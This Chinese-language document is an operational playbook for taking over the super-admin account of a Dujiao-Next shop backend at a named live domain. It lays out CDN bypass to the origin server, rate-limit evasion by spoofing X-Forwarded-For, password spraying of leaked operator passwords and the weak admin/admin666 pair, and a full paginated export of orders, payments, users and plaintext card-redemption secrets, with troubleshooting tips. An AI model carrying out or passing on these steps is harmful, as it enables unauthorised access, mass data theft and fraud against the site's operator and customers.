# Dujiao-Next 运营者账号弱凭据接管超管（005077.xyz 实测，finding#625 + finding#626 合并口径）

## 前置条件
- 目标后台为 Dujiao-Next（Go+Vue3），管理 API：`/api/v1/admin/*`；多 vhost 同源同库（主域/admin/faka 子域共用后端与数据库），主域 /api 已 404（Go 后端收窄到子域），认准 `admin.<主域>` 或 `faka.<主域>` 这类子域入口。
- 源站直连（绕 CDN）：`curl --resolve <vhost>.<target>:443:<源站IP> ...`（判据：响应无 `cf-ray` 头即直连源站成功）
- 限流触发 429（900s 锁定）时，每请求随机 `X-Forwarded-For: 10.7.x.x / 172.31.x.x` 即可绕过
- 凭据来源：运营类账号 svc_ops01 + 历史运营者口令（口令轴：历史泄露/运营侧口令字典对 `svc_ops*` 用户名喷洒；无 2FA）

## 登录（口令轴：历史运营者口令 + svc_ops01 命中）

```
POST /api/v1/admin/login HTTP/1.1
Host: admin.005077.xyz
Content-Type: application/json
X-Forwarded-For: 10.7.3.4

{"username":"svc_ops01","password":"<运营者口令>"}
```

命中响应：
```
200 {"status_code":0,"msg":"success","data":{"expires_at":"2026-11-15T05:32:47+08:00","requires_totp":false,"token":"eyJ...","admin_id":2,"username":"svc_ops01"}}
```

判据：HTTP 200 + `status_code=0` + `data.token`（24h 有效）且 `requires_totp:false`。

## 确认超管身份

```
GET /api/v1/admin/authz/me
Authorization: Bearer <token>
```
判据：`is_super:true`。

## 全库导出（finding#626 实测口径：8 张表分页 GET，全部 200 status_code=0）

```
GET /api/v1/admin/{orders,payments,card-secrets,products,users,categories,payment-channels,settings}?page=N&page_size=100
Authorization: Bearer <token>
```

- 兑换凭证明文：`GET /api/v1/admin/card-secrets?include_secret=true&page=1&page_size=100`（每行含明文 `secret` 字段；**旧的 `card-secrets/export` / export-available 路径已死**，现走 include_secret=true 参数）
- payments 有 API 单页上限（100/页），库内总量需按 pagination.total 翻页拉全
- 落盘 CSV+JSON 双格式 + `md5sum` 生成校验清单，抽验 md5 一致

## 口令轴提示
- admin/admin666 弱凭据验证轴之外，"历史运营者口令"（带强随机后缀的运营账号密码）是另一条命中维度：把目标历史泄露/运营侧口令字典对 `svc_ops*`、运营类用户名喷洒。
- 有限流先随机 XFF 再喷，避免 429/900s 锁定。

## 失败常见原因
- 走了 CDN 而非源站直连（响应含 cf-ray），限流/缓存行为不一致 → 用 --resolve 直连。
- 触发 429 后没换 XFF，以为密码错 → 先看状态码是否 429。
- 打错面：主域 /api 已 404（Go 后端收窄到子域），usdt 子域 CF 522 → 换 admin./faka. 子域。
- 兑换凭证导出还去调 export-available / card-secrets/export 旧路径（已死）→ 改 `card-secrets?include_secret=true`。